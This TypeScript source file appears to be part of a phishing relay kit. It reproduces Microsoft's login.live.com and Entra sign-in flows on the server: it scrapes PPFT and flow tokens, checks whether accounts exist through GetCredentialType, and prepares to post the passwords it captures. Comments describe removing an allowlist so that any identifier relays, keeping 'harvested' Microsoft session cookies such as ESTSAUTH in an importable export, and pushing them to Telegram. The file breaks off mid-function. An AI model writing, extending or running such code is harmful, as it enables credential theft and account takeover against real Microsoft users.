/*
  Server-side Microsoft live relay (NOTES.md #3, option 3).
  The browser never talks to login.live.com. This module runs inside our
  Next.js route handlers and reproduces the real flow: bootstrap the sign
  in page for a cookie jar plus the PPFT token, check the credential type,
  then post the password.

  Two real gates, in order:
  1. flow state correlation (PPFT + contextid/opid/uaid + cookie continuity)
  2. Microsoft's own risk engine (captcha or lockout on their side)

  The RELAY_ALLOWLIST gate is gone (Emmanuel, 2026-12-11): every
  identifier relays, so Microsoft accounts created later can be tested
  without editing config.

  Harvested cookies keep their full Set-Cookie attributes in Emmanuel's
  export shape (domain, httpOnly, path, secure, expiry, name, value) so
  the session file and the Telegram push stay importable.

  Local only. Showcase use only. Never deployed.
*/

const LOGIN_HOST = "https://login.live.com";
const LOGIN_HOSTNAME = "login.live.com";
const LOGIN_PAGE = `${LOGIN_HOST}/login.srf`;
const GET_CREDENTIAL_TYPE = `${LOGIN_HOST}/GetCredentialType.srf`;
const POST_PASSWORD = `${LOGIN_HOST}/ppsecure/post.srf`;
const ORIGIN = LOGIN_HOST;
const REFERER = `${LOGIN_PAGE}?mkt=EN-US&lc=1033`;

/* NOTES.md #10: the identifier check falls back to the Entra (AAD)
   sign in stack when login.live.com answers NotExist. The bootstrap
   walks the real authorize interrupt: GET the authorize URL renders
   the BssoInterrupt page, POSTing its urlPost with the oauth params
   in the body lands the ConvergedSignIn page, whose $Config carries
   the flowToken (sFT), the request context (sCtx), and the
   urlGetCredentialType endpoint. The client id is Microsoft Office's
   public first party client, no secret involved. */
const AAD_HOST = "https://login.microsoftonline.com";
const AAD_HOSTNAME = "login.microsoftonline.com";
const AAD_AUTHORIZE = `${AAD_HOST}/common/oauth2/v2.0/authorize`;
const AAD_CLIENT_ID = "d3590ed6-52b3-4102-aeff-aad2292ab01c";
const AAD_REDIRECT_URI = `${AAD_HOST}/common/oauth2/nativeclient`;
const AAD_GCT_FALLBACK = `${AAD_HOST}/common/GetCredentialType?mkt=en-US`;

/* Which Microsoft stack answered the existence question. Both hosts
   ride the response, the session record, and every harvested cookie. */
export type RelaySource = "login.live.com" | "login.microsoftonline.com";

const CHROME_UA =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 " +
  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36";

const REQUEST_TIMEOUT_MS = 10000;

/* Emmanuel's cookie export shape, key order included. The trailing
   source field names the host that set the cookie so the export
   shows which stack contributed which cookie (NOTES.md #10). */
export type HarvestedCookie = {
  domain: string;
  httpOnly: boolean;
  path: string;
  secure: boolean;
  expiry: number;
  name: string;
  value: string;
  source: RelaySource;
};

export type CookieJar = {
  cookies: Map<string, string>;
  meta: Map<string, HarvestedCookie>;
  raw: string;
};

/* Page config the password form reads at runtime (fe.Ay / ep instances
   in the fluent bundle). Every value comes from the login.srf markup,
   never hardcoded: urlPost is the real POST target with its flow query
   string, sRandomBlob rides as PPSX, and the flags steer the Rk body
   fields (fspost, CookieDisclosure, IsFidoSupported, i13, LoginOptions). */
export type RelayPageConfig = {
  postUrl: string;
  rawQueryString: string;
  randomBlob: string;
  flowTokenName: string;
  ctx: string;
  canary: string;
  showCookieBanner: boolean;
  isFidoSupported: boolean;
  defaultLoginOptions: number;
  forceSignin: boolean;
  foundMsas: string;
  rngcDefaultType: string;
  rngcEntropy: string;
  rngcSessionIdentifier: string;
};

export const DEFAULT_PAGE_CONFIG: RelayPageConfig = {
  postUrl: "",
  rawQueryString: "",
  randomBlob: "",
  flowTokenName: "PPFT",
  ctx: "",
  canary: "",
  showCookieBanner: false,
  isFidoSupported: false,
  defaultLoginOptions: 0,
  forceSignin: false,
  foundMsas: "",
  rngcDefaultType: "",
  rngcEntropy: "",
  rngcSessionIdentifier: "",
};

export type RelayFlowState = {
  jar: CookieJar;
  ppft: string;
  contextid: string;
  opid: string;
  uaid: string;
  referer: string;
  flowToken?: string;
  gctQuery?: string;
  config: RelayPageConfig;
};

export type RelayResult =
  | { ok: true; flow: RelayFlowState; detail?: Record<string, unknown> }
  | { ok: false; error: string; status: number | null; detail?: unknown };

export type CheckEmailResult =
  | {
      ok: true;
      exists: boolean;
      ifExistsResult: number;
      source: RelaySource;
      raw?: Record<string, unknown>;
    }
  | { ok: false; error: string; status: number | null; detail?: unknown };

/* j.L4 in the live login-fluent bundle. 0 and 8 are the two codes that
   mean the account is real and the classic password step applies.
   8 is ExistsInAcma: Microsoft answers with AcmaProperties plus a
   continuation token for login.microsoft.com rather than a flowToken,
   and the bundle issues a Redirect instead of a password box. Our clone
   keeps the password step locally so the relay still has somewhere to
   post. Every other code fails closed to the caller. */
const PASSWORD_STEP_CODES = new Set([0, 8]);

/* Flow state crosses the session file between the two routes, so it must
   serialize cleanly: the cookie jar rides as a single header string. */
export type StoredFlow = {
  cookies: string;
  ppft: string;
  contextid: string;
  opid: string;
  uaid: string;
  referer: string;
  flowToken?: string;
  gctQuery?: string;
  config?: RelayPageConfig;
  /* Full Set-Cookie attributes ride along so the session file round
     trip keeps httpOnly, secure, path, expiry, and the real domain.
     Without this the export to Telegram ships placeholder flags. */
  cookieMeta?: HarvestedCookie[];
};

export function serializeFlow(flow: RelayFlowState): StoredFlow {
  return {
    cookies: flow.jar.raw,
    ppft: flow.ppft,
    contextid: flow.contextid,
    opid: flow.opid,
    uaid: flow.uaid,
    referer: flow.referer,
    flowToken: flow.flowToken,
    gctQuery: flow.gctQuery,
    config: flow.config,
    cookieMeta: [...flow.jar.meta.values()],
  };
}

export function deserializeFlow(stored: StoredFlow): RelayFlowState {
  const cookies = new Map<string, string>();
  for (const pair of stored.cookies.split("; ")) {
    const eq = pair.indexOf("=");
    if (eq > 0) cookies.set(pair.slice(0, eq), pair.slice(eq + 1));
  }
  const meta = new Map<string, HarvestedCookie>();
  for (const cookie of stored.cookieMeta ?? []) {
    meta.set(cookie.name, cookie);
  }
  /* Older session files carry no cookieMeta. Rebuild with defaults,
     then fill any name the metadata list somehow missed. The default
     source is login.live.com: files written before NOTES.md #10 only
     ever held that host's cookies. */
  for (const [name, value] of cookies) {
    if (!meta.has(name)) {
      meta.set(name, {
        domain: LOGIN_HOSTNAME,
        httpOnly: false,
        path: "/",
        secure: false,
        expiry: 0,
        name,
        value,
        source: "login.live.com",
      });
    } else {
      meta.get(name)!.value = value;
    }
  }
  return {
    jar: { cookies, meta, raw: stored.cookies },
    ppft: stored.ppft,
    contextid: stored.contextid,
    opid: stored.opid,
    uaid: stored.uaid,
    referer: stored.referer,
    flowToken: stored.flowToken,
    gctQuery: stored.gctQuery,
    config: { ...DEFAULT_PAGE_CONFIG, ...(stored.config ?? {}) },
  };
}

function createJar(): CookieJar {
  return { cookies: new Map(), meta: new Map(), raw: "" };
}

/* Parse one Set-Cookie header into the full export object. Missing
   attributes fall back the way browsers do: host-only domain, path /,
   session expiry 0. The source names the host that sent the header. */
function parseSetCookie(
  header: string,
  defaultDomain: string,
  source: RelaySource,
): HarvestedCookie | null {
  const parts = header.split(";");
  const first = parts[0];
  const eq = first.indexOf("=");
  if (eq <= 0) return null;
  const name = first.slice(0, eq).trim();
  const value = first.slice(eq + 1).trim();
  if (!name) return null;

  let domain = defaultDomain;
  let cookiePath = "/";
  let secure = false;
  let httpOnly = false;
  let expiry = 0;

  for (const attr of parts.slice(1)) {
    const trimmed = attr.trim();
    const sep = trimmed.indexOf("=");
    const key = (sep < 0 ? trimmed : trimmed.slice(0, sep))
      .trim()
      .toLowerCase();
    const val = sep < 0 ? "" : trimmed.slice(sep + 1).trim();
    if (key === "domain" && val) {
      domain = val;
    } else if (key === "path" && val) {
      cookiePath = val;
    } else if (key === "secure") {
      secure = true;
    } else if (key === "httponly") {
      httpOnly = true;
    } else if (key === "expires" && val) {
      const time = Date.parse(val);
      if (!Number.isNaN(time)) expiry = Math.floor(time / 1000);
    } else if (key === "max-age" && val) {
      const seconds = Number.parseInt(val, 10);
      if (Number.isFinite(seconds)) {
        expiry = Math.floor(Date.now() / 1000) + seconds;
      }
    }
  }

  return {
    domain,
    httpOnly,
    path: cookiePath,
    secure,
    expiry,
    name,
    value,
    source,
  };
}

function absorbSetCookie(
  jar: CookieJar,
  setCookieHeaders: string[],
  defaultDomain: string,
  source: RelaySource,
): void {
  for (const header of setCookieHeaders) {
    const parsed = parseSetCookie(header, defaultDomain, source);
    if (!parsed) continue;
    jar.cookies.set(parsed.name, parsed.value);
    jar.meta.set(parsed.name, parsed);
  }
  jar.raw = [...jar.cookies.entries()]
    .map(([name, value]) => `${name}=${value}`)
    .join("; ");
}

/* Fold a second host's jar into the flow jar so one export carries
   cookies from both stacks, each tagged with its source. A name the
   target already holds keeps the target's entry: jars are keyed by
   cookie name, and the live.com jar is the one the password step
   treats as primary. */
export function mergeJar(target: CookieJar, extra: CookieJar): void {
  for (const [name, meta] of extra.meta) {
    if (target.meta.has(name)) continue;
    target.meta.set(name, meta);
    target.cookies.set(name, meta.value);
  }
  target.raw = [...target.cookies.entries()]
    .map(([name, value]) => `${name}=${value}`)
    .join("; ");
}

function baseHeaders(jar: CookieJar, extra?: Record<string, string>) {
  return {
    "user-agent": CHROME_UA,
    "accept-language": "en-US,en;q=0.9",
    accept:
      "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    origin: ORIGIN,
    referer: REFERER,
    ...(jar.cookies.size ? { cookie: jar.raw } : {}),
    ...extra,
  };
}

function summarizeResponse(res: Response): Record<string, unknown> {
  return {
    status: res.status,
    url: res.url,
    location: res.headers.get("location"),
    contentType: res.headers.get("content-type"),
  };
}

export function extractHtml(html: string, pattern: RegExp): string | null {
  const match = html.match(pattern);
  return match ? (match[1] ?? null) : null;
}

function findAny(doc: string, patterns: RegExp[]): string | null {
  for (const pattern of patterns) {
    const value = doc.match(pattern)?.[1];
    if (value) return value;
  }
  return null;
}

/* The live page serializes its markup with escaped quotes
   (name=\"PPFT\" ... value=\"...\"). Match against the normalized copy
   first, then the raw html, and reject captures that are obviously not
   a token: the old fallback regex grabbed a lone backslash this way and
   Microsoft answered ErrorHR 800434D5. */
const PPFT_PATTERNS: RegExp[] = [
  /name="PPFT"[^>]*value="([^"]+)"/i,
  /value="([^"]+)"[^>]*name="PPFT"/i,
  /id="i0327"[^>]*value="([^"]+)"/i,
  /"PPFT"\s*:\s*"([^"]+)"/i,
  /ppft[^=]*=([^&"']+)/i,
];

const CONTEXTID_PATTERNS: RegExp[] = [
  /[?&]contextid=([A-F0-9]+)/i,
  /"contextid"\s*:\s*"([^"]+)"/i,
];

const OPID_PATTERNS: RegExp[] = [
  /[?&]opid=([A-F0-9]+)/i,
  /"opid"\s*:\s*"([^"]+)"/i,
];

const UAID_PATTERNS: RegExp[] = [
  /[?&]uaid=([a-z0-9-]+)/i,
  /"uaid"\s*:\s*"([^"]+)"/i,
];

const GCT_QUERY_PATTERNS: RegExp[] = [
  /GetCredentialType\.srf\?([^"'\\\s<]+)/i,
];

function findPpft(doc: string): string | null {
  for (const pattern of PPFT_PATTERNS) {
    const value = doc.match(pattern)?.[1];
    if (value && value.length >= 16 && !value.includes("\\")) return value;
  }
  return null;
}

/* Page config keys ride as JSON inside the login.srf markup, sometimes
   with escaped quotes. Match the normalized copy first, then raw html.
   Unescape &amp; so urlPost and sRawQueryString come back with real
   separators. */
function configString(doc: string, key: string): string | null {
  const match = doc.match(new RegExp(`"${key}"\\s*:\\s*"([^"]*)"`));
  return match ? match[1].replace(/&amp;/g, "&") : null;
}

function configBool(doc: string, key: string): boolean | null {
  const match = doc.match(new RegExp(`"${key}"\\s*:\\s*(true|false)`));
  return match ? match[1] === "true" : null;
}

function configInt(doc: string, key: string): number | null {
  const match = doc.match(new RegExp(`"${key}"\\s*:\\s*(-?\\d+)`));
  return match ? Number(match[1]) : null;
}

/* Step 1: load the sign in page, capture cookies, pull PPFT and the
   contextid/opid/uaid the page embeds, plus the exact query string the
   page itself uses when it calls GetCredentialType. */
export async function bootstrapFlow(): Promise<RelayResult> {
  const jar = createJar();
  let res: Response;
  try {
    res = await fetch(LOGIN_PAGE + "?mkt=EN-US&lc=1033", {
      method: "GET",
      headers: {
        "user-agent": CHROME_UA,
        "accept-language": "en-US,en;q=0.9",
        accept:
          "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
      },
      redirect: "manual",
      cache: "no-store",
      signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS),
    });
  } catch (error) {
    return { ok: false, error: `bootstrap_network: ${String(error)}`, status: null };
  }

  absorbSetCookie(jar, res.headers.getSetCookie(), LOGIN_HOSTNAME, "login.live.com");

  let html = "";
  try {
    html = await res.text();
  } catch (error) {
    return { ok: false, error: `bootstrap_body: ${String(error)}`, status: res.status };
  }

  const normalized = html.replace(/\\"/g, '"');

  /* Page config the real password form reads at runtime (fe.Ay / ep
     instances in the fluent bundle). Extracted from the sign in page
     config, never hardcoded. Absent keys fall back to the bundle
     defaults: ctx "", canary "", showCookieBanner false, isFidoSupported
     false, defaultLoginOptions 0 (so LoginOptions 3 / i13 0), forceSignin
     false, foundMsas "", rngc fields empty, flowTokenName "PPFT". */
  const cfg: RelayPageConfig = {
    postUrl:
      configString(normalized, "urlPost") ??
      configString(html, "urlPost") ??
      "",
    rawQueryString:
      configString(normalized, "sRawQueryString") ??
      configString(html, "sRawQueryString") ??
      "",
    randomBlob:
      configString(normalized, "sRandomBlob") ??
      configString(html, "sRandomBlob") ??
      "",
    flowTokenName:
      configString(normalized, "sFTName") ??
      configString(html, "sFTName") ??
      "PPFT",
    ctx: configString(normalized, "sCtx") ?? configString(html, "sCtx") ?? "",
    canary:
      configString(normalized, "canary") ??
      configString(normalized, "sCanary") ??
      configString(html, "canary") ??
      configString(html, "sCanary") ??
      "",
    showCookieBanner:
      configBool(normalized, "fShowCookieBanner") ??
      configBool(html, "fShowCookieBanner") ??
      false,
    isFidoSupported:
      configBool(normalized, "fIsFidoSupported") ??
      configBool(html, "fIsFidoSupported") ??
      false,
    defaultLoginOptions:
      configInt(normalized, "iDefaultLoginOptions") ??
      configInt(html, "iDefaultLoginOptions") ??
      0,
    forceSignin:
      configBool(normalized, "fPOST_ForceSignin") ??
      configBool(html, "fPOST_ForceSignin") ??
      false,
    foundMsas:
      configString(normalized, "sFoundMSAs") ??
      configString(html, "sFoundMSAs") ??
      "",
    rngcDefaultType:
      configString(normalized, "sPOST_PaginatedLoginStateRNGCDefaultType") ??
      "",
    rngcEntropy:
      configString(normalized, "sPOST_PaginatedLoginStateRNGCEntropy") ?? "",
    rngcSessionIdentifier:
      configString(normalized, "sPOST_PaginatedLoginStateRNGCSLK") ?? "",
  };

  const ppft = findPpft(normalized) ?? findPpft(html);
  const contextid =
    findAny(normalized, CONTEXTID_PATTERNS) ??
    findAny(html, CONTEXTID_PATTERNS);
  const opid =
    findAny(normalized, OPID_PATTERNS) ?? findAny(html, OPID_PATTERNS);
  const uaid =
    findAny(normalized, UAID_PATTERNS) ?? findAny(html, UAID_PATTERNS);
  const gctQueryRaw =
    findAny(html, GCT_QUERY_PATTERNS) ??
    findAny(normalized, GCT_QUERY_PATTERNS);
  const gctQuery = gctQueryRaw ? gctQueryRaw.replace(/&amp;/g, "&") : undefined;
  const bk = findAny(html, [/[?&]bk=(\d+)/i]);

  if (!ppft) {
    return {
      ok: false,
      error: "ppft_token_not_found",
      status: res.status,
      detail: { pageBytes: html.length, hasForm: html.includes("signin") },
    };
  }

  /* The referer the real browser sends is the full page URL with the
     flow ids in it, not the bare login.srf query. */
  const pageParams = new URLSearchParams();
  if (contextid) pageParams.set("contextid", contextid);
  if (opid) pageParams.set("opid", opid);
  pageParams.set("mkt", "EN-US");
  pageParams.set("lc", "1033");
  if (bk) pageParams.set("bk", bk);
  if (uaid) pageParams.set("uaid", uaid);
  const referer = `${LOGIN_PAGE}?${pageParams.toString()}`;

  const flow: RelayFlowState = {
    jar,
    ppft,
    contextid: contextid ?? "",
    opid: opid ?? "",
    uaid: uaid ?? "",
    referer,
    gctQuery,
    config: cfg,
  };

  return {
    ok: true,
    flow,
    detail: {
      status: res.status,
      cookies: [...jar.cookies.keys()],
      hasContextId: Boolean(contextid),
      hasOpid: Boolean(opid),
      hasUaid: Boolean(uaid),
      hasGctQuery: Boolean(gctQuery),
      referer,
    },
  };
}

/* Step 2: GetCredentialType with the query string the page embeds.
   ExistsResult 0 or 8 means the account is real. An ErrorHR payload or
   any 200 without IfExistsResult is a flow rejection from Microsoft,
   never an answer about the account, so it fails closed. */
export async function checkEmail(
  flow: RelayFlowState,
  identifier: string,
): Promise<CheckEmailResult> {
  const fallbackQuery =
    flow.opid || flow.uaid
      ? new URLSearchParams({
          ...(flow.opid ? { opid: flow.opid } : {}),
          mkt: "EN-US",
          lc: "1033",
          ...(flow.uaid ? { uaid: flow.uaid } : {}),
        }).toString()
      : "";
  const query = flow.gctQuery ?? fallbackQuery;
  const target = query ? `${GET_CREDENTIAL_TYPE}?${query}` : GET_CREDENTIAL_TYPE;

  /* The live bundle builds this request as JSON, not form data: bd() does
     JSON.stringify(rd(state, opts, allowUserNameSignIn)) and F() sets
     Content-Type application/json. Sending form fields is what made
     Microsoft answer ErrorHR 800434D5. Fields below follow rd() with the
     live page config resolved: context "", showCookieBanner false,
     gctFederationFlags 3, isHosted false (so federationFlags stays 3),
     isFidoSupported true, isRemoteNGCSupported true, and the rest false.
     checkCurrentIdpOnly true forces isOtherIdpSupported false.
     xs() lowercases the username; for an email it returns it unchanged. */
  const body = JSON.stringify({
    checkPhones: false,
    country: "",
    federationFlags: 3,
    flowToken: flow.ppft,
    forceotclogin: false,
    isCookieBannerShown: false,
    isExternalFederationDisallowed: false,
    isFederationDisabled: false,
    isFidoSupported: true,
    isOtherIdpSupported: false,
    isReactLoginRequest: true,
    isRemoteConnectSupported: false,
    isRemoteNGCSupported: true,
    isSignup: false,
    originalRequest: "",
    otclogindisallowed: false,
    uaid: flow.uaid,
    username: identifier.trim().toLowerCase(),
  });

  /* Headers follow A(): hpgid from initialPageId (config hpgid 33),
     hpgact from initialActionId (config hpgact absent, default 0),
     correlationId and client-request-id from the unauthenticated session
     id. apiCanary is absent so no canary header is sent. */
  let res: Response;
  try {
    res = await fetch(target, {
      method: "POST",
      headers: baseHeaders(flow.jar, {
        "content-type": "application/json; charset=utf-8",
        accept: "application/json",
        hpgid: "33",
        hpgact: "0",
        correlationId: flow.uaid,
        "client-request-id": flow.uaid,
        referer: flow.referer,
      }),
      body,
      redirect: "manual",
      cache: "no-store",
      signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS),
    });
  } catch (error) {
    return { ok: false, error: `getcredentialtype_network: ${String(error)}`, status: null };
  }

  absorbSetCookie(flow.jar, res.headers.getSetCookie(), LOGIN_HOSTNAME, "login.live.com");

  let payload: Record<string, unknown> | null = null;
  let rawText = "";
  try {
    rawText = await res.text();
    payload = JSON.parse(rawText) as Record<string, unknown>;
  } catch {
    payload = null;
  }

  const summary = {
    ...summarizeResponse(res),
    bodyPreview: rawText.slice(0, 400),
  };

  if (res.status === 200 && payload) {
    const ifExistsResult = payload.IfExistsResult;
    const answered =
      ifExistsResult !== undefined && ifExistsResult !== null;
    if (!answered) {
      return {
        ok: false,
        error: `getcredentialtype_errorhr_${String(
          payload.ErrorHR ?? "unknown",
        )}`,
        status: res.status,
        detail: summary,
      };
    }
    const code = Number(ifExistsResult);
    const exists = PASSWORD_STEP_CODES.has(code);
    /* The live bundle dispatches SetFlowTokenValue from this response,
       so authState.flowTokenValue becomes the GetCredentialType token
       when Microsoft returns one. Persist it into the flow so the
       password post carries it; the page PPFT stays the fallback for
       codes (like 8) that return no flowToken. */
    if (typeof payload.flowToken === "string" && payload.flowToken) {
      flow.flowToken = payload.flowToken;
    }
    return {
      ok: true,
      exists,
      ifExistsResult: code,
      source: "login.live.com",
      raw: {
        IfExistsResult: ifExistsResult ?? null,
        ErrorHR: payload.ErrorHR ?? null,
        flowToken: typeof payload.flowToken === "string" ? payload.flowToken : null,
        CTType: payload.CTType ?? null,
        ...summary,
      },
    };
  }

  if (res.status >= 400) {
    return {
      ok: false,
      error: `getcredentialtype_status_${res.status}`,
      status: res.status,
      detail: summary,
    };
  }

  return {
    ok: false,
    error: "getcredentialtype_unexpected_shape",
    status: res.status,
    detail: summary,
  };
}

/* NOTES.md #10: the Entra stack. Bootstrap walks the real authorize
   interrupt (GET authorize -> BssoInterrupt page -> POST urlPost ->
   ConvergedSignIn page), then checkEmailAad posts GetCredentialType
   the way the converged bundle builds it. Every value is read from
   the page $Config, never hardcoded beyond the public client id. */
export type AadFlowState = {
  jar: CookieJar;
  flowToken: string;
  sCtx: string;
  country: string;
  hpgid: number;
  hpgact: number;
  correlationId: string;
  sessionId: string;
  urlGetCredentialType: string;
  isRemoteNGCSupported: boolean;
  isFidoSupported: boolean;
  federationFlags: number;
  referer: string;
};

export type AadBootstrapResult =
  | { ok: true; flow: AadFlowState; detail?: Record<string, unknown> }
  | { ok: false; error: string; status: number | null; detail?: unknown };

/* Exported: the browser relay navigates to this same authorize URL for
   Entra-sourced identifiers, so both paths share one definition. */
export function aadAuthorizeUrl(): string {
  const params = new URLSearchParams({
    client_id: AAD_CLIENT_ID,
    response_type: "code",
    scope: "openid",
    redirect_uri: AAD_REDIRECT_URI,
  });
  return `${AAD_AUTHORIZE}?${params.toString()}`;
}

function pageId(html: string): string | null {
  return html.match(/<meta name="PageID" content="([^"]+)"/i)?.[1] ?? null;
}

/* The interrupt urlPost rides with & and = escaped as unicode
   escapes inside the $Config JSON string. Decode every escape
   sequence the way the page's own JavaScript would. */
function unescapeConfigString(value: string): string {
  return value.replace(/\\u([0-9a-fA-F]{4})/g, (_, hex: string) =>
    String.fromCharCode(Number.parseInt(hex, 16)),
  );
}

function resolveAadUrl(url: string): string {
  if (/^https?:\/\//i.test(url)) return url;
  if (url.startsWith("//")) return `https:${url}`;
  if (url.startsWith("/")) return `${AAD_HOST}${url}`;
  return `${AAD_HOST}/${url}`;
}

function aadBaseHeaders(jar: CookieJar, extra?: Record<string, string>) {
  return {
    "user-agent": CHROME_UA,
    "accept-language": "en-US,en;q=0.9",
    accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    origin: AAD_HOST,
    ...(jar.cookies.size ? { cookie: jar.raw } : {}),
    ...extra,
  };
}

/* Step 1 + 2 of the Entra bootstrap: authorize interrupt, then the
   converged sign in page. Either page already being the sign in page
   (sFT present) skips the interrupt POST. */
export async function bootstrapAadFlow(): Promise<AadBootstrapResult> {
  const jar = createJar();
  const authorizeUrl = aadAuthorizeUrl();

  let res: Response;
  try {
    res = await fetch(authorizeUrl, {
      method: "GET",
      headers: {
        "user-agent": CHROME_UA,
        "accept-language": "en-US,en;q=0.9",
        accept:
          "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
      },
      redirect: "manual",
      cache: "no-store",
      signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS),
    });
  } catch (error) {
    return {
      ok: false,
      error: `aad_authorize_network: ${String(error)}`,
      status: null,
    };
  }

  absorbSetCookie(jar, res.headers.getSetCookie(), AAD_HOSTNAME, "login.microsoftonline.com");

  let html = "";
  try {
    html = await res.text();
  } catch (error) {
    return {
      ok: false,
      error: `aad_authorize_body: ${String(error)}`,
      status: res.status,
    };
  }

  /* Sign in page already? Keep walking. Otherwise the interrupt page
     must hand back its urlPost, and the oauth params go in the POST
     body: AADSTS900144 rejects the hop without client_id there. */
  let page = pageId(html);
  let finalUrl = authorizeUrl;
  if (!configString(html, "sFT")) {
    const urlPostRaw = configString(html, "urlPost");
    if (!urlPostRaw || page !== "BssoInterrupt") {
      return {
        ok: false,
        error: "aad_interrupt_unexpected_page",
        status: res.status,
        detail: { pageId: page, hasUrlPost: Boolean(urlPostRaw) },
      };
    }
    const urlPost = resolveAadUrl(unescapeConfigString(urlPostRaw));
    let postRes: Response;
    try {
      postRes = await fetch(urlPost, {
        method: "POST",
        headers: aadBaseHeaders(jar, {
          "content-type": "application/x-www-form-urlencoded",
          referer: authorizeUrl,
        }),
        body: new URLSearchParams({
          client_id: AAD_CLIENT_ID,
          response_type: "code",
          scope: "openid",
          redirect_uri: AAD_REDIRECT_URI,
        }).toString(),
        redirect: "manual",
        cache: "no-store",
        signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS),
      });
    } catch (error) {
      return {
        ok: false,
        error: `aad_signin_network: ${String(error)}`,
        status: null,
      };
    }
    absorbSetCookie(jar, postRes.headers.getSetCookie(), AAD_HOSTNAME, "login.microsoftonline.com");
    try {
      html = await postRes.text();
    } catch (error) {
      return {
        ok: false,
        error: `aad_signin_body: ${String(error)}`,
        status: postRes.status,
      };
    }
    page = pageId(html);
    finalUrl = urlPost;
  }

  if (page !== "ConvergedSignIn") {
    return {
      ok: false,
      error: "aad_signin_unexpected_page",
      status: res.status,
      detail: { pageId: page, preview: html.slice(0, 300) },
    };
  }

  const flowToken = configString(html, "sFT") ?? "";
  if (!flowToken) {
    return {
      ok: false,
      error: "aad_flowtoken_missing",
      status: res.status,
      detail: { pageId: page },
    };
  }

  const flow: AadFlowState = {
    jar,
    flowToken,
    sCtx: configString(html, "sCtx") ?? "",
    country: configString(html, "country") ?? "",
    hpgid: configInt(html, "hpgid") ?? 0,
    hpgact: configInt(html, "hpgact") ?? 0,
    correlationId: configString(html, "correlationId") ?? "",
    sessionId: configString(html, "sessionId") ?? "",
    urlGetCredentialType:
      configString(html, "urlGetCredentialType") ?? AAD_GCT_FALLBACK,
    isRemoteNGCSupported: configBool(html, "fIsRemoteNGCSupported") ?? false,
    isFidoSupported: configBool(html, "fIsFidoSupported") ?? false,
    federationFlags: configInt(html, "iGctFederationFlags") ?? 0,
    referer: finalUrl,
  };

  return {
    ok: true,
    flow,
    detail: {
      status: res.status,
      pageId: page,
      cookies: [...jar.cookies.keys()],
      hpgid: flow.hpgid,
      correlationId: flow.correlationId,
    },
  };
}

/* GetCredentialType on the Entra stack, body shape copied from the
   converged bundle: username (the bundle's unsafe_username key is
   stripped to username before send), flowToken from sCtx state, and
   the config flags. IfExistsResult 0 or 8 reads as exists, same
   j.L4 contract as login.live.com. The response FlowToken replaces
   the page token for any later hop. */
export async function checkEmailAad(
  flow: AadFlowState,
  identifier: string,
): Promise<CheckEmailResult> {
  const body = JSON.stringify({
    username: identifier.trim().toLowerCase(),
    isOtherIdpSupported: false,
    checkPhones: false,
    isRemoteNGCSupported: flow.isRemoteNGCSupported,
    isCookieBannerShown: false,
    isFidoSupported: flow.isFidoSupported,
    originalRequest: flow.sCtx,
    country: flow.country,
    forceotclogin: false,
    isExternalFederationDisallowed: false,
    isRemoteConnectSupported: false,
    federationFlags: flow.federationFlags,
    isSignup: false,
    flowToken: flow.flowToken,
  });

  const target =
    flow.urlGetCredentialType || AAD_GCT_FALLBACK;
  let res: Response;
  try {
    res = await fetch(target, {
      method: "POST",
      headers: aadBaseHeaders(flow.jar, {
        "content-type": "application/json; charset=utf-8",
        accept: "application/json",
        hpgid: String(flow.hpgid || 0),
        hpgact: String(flow.hpgact || 0),
        ...(flow.correlationId
          ? { "client-request-id": flow.correlationId }
          : {}),
        ...(flow.sessionId ? { hpgrequestid: flow.sessionId } : {}),
        referer: flow.referer,
      }),
      body,
      redirect: "manual",
      cache: "no-store",
      signal: AbortSignal.timeout(REQUEST_TIMEOUT_MS),
    });
  } catch (error) {
    return {
      ok: false,
      error: `aad_getcredentialtype_network: ${String(error)}`,
      status: null,
    };
  }

  absorbSetCookie(flow.jar, res.headers.getSetCookie(), AAD_HOSTNAME, "login.microsoftonline.com");

  let payload: Record<string, unknown> | null = null;
  let rawText = "";
  try {
    rawText = await res.text();
    payload = JSON.parse(rawText) as Record<string, unknown>;
  } catch {
    payload = null;
  }

  const summary = {
    ...summarizeResponse(res),
    bodyPreview: rawText.slice(0, 400),
  };

  if (res.status === 200 && payload) {
    /* The Entra error envelope rides HTTP 200: {error:{code,message}}
       is a rejection, never an answer about the account. */
    const envelope = payload.error;
    if (envelope && typeof envelope === "object") {
      const err = envelope as Record<string, unknown>;
      return {
        ok: false,
        error: `aad_getcredentialtype_${String(err.message ?? err.code ?? "unknown")}`,
        status: res.status,
        detail: summary,
      };
    }
    const ifExistsResult = payload.IfExistsResult;
    if (ifExistsResult === undefined || ifExistsResult === null) {
      return {
        ok: false,
        error: "aad_getcredentialtype_unexpected_shape",
        status: res.status,
        detail: summary,
      };
    }
    const code = Number(ifExistsResult);
    const exists = PASSWORD_STEP_CODES.has(code);
    if (typeof payload.FlowToken === "string" && payload.FlowToken) {
      flow.flowToken = payload.FlowToken;
    }
    return {
      ok: true,
      exists,
      ifExistsResult: code,
      source: "login.microsoftonline.com",
      raw: {
        IfExistsResult: ifExistsResult ?? null,
        ThrottleStatus: payload.ThrottleStatus ?? null,
        IsUnmanaged: payload.IsUnmanaged ?? null,
        FlowToken:
          typeof payload.FlowToken === "string" ? payload.FlowToken : null,
        ...summary,
      },
    };
  }

  if (res.status >= 400) {
    return {
      ok: false,
      error: `aad_getcredentialtype_status_${res.status}`,
      status: res.status,
      detail: summary,
    };
  }

  return {
    ok: false,
    error: "aad_getcredentialtype_unexpected_shape",
    status: res.status,
    detail: summary,
  };
}

/* Session cookies Microsoft sets on a successful password post. */
function sessionNames(flow: RelayFlowState): string[] {
  return [...flow.jar.cookies.keys()].filter((name) =>
    /RPSessionCookie|MicrosoftAccount|ESTSAUTH|estsp|SessionId|NAP|AadAuth/i.test(name),
  );
}

/* The real POST target is the page config urlPost, which carries the
   flow query string (mkt, contextid, opid, bk, uaid, pid). When the
   config key is missing, rebuild it from the captured query plus the
   flow ids so the target still matches the live page shape. */
function passwordPostUrl(flow: RelayFlowState): string {
  const cfg = flow.config;
  if (cfg.postUrl) return cfg.postUrl;
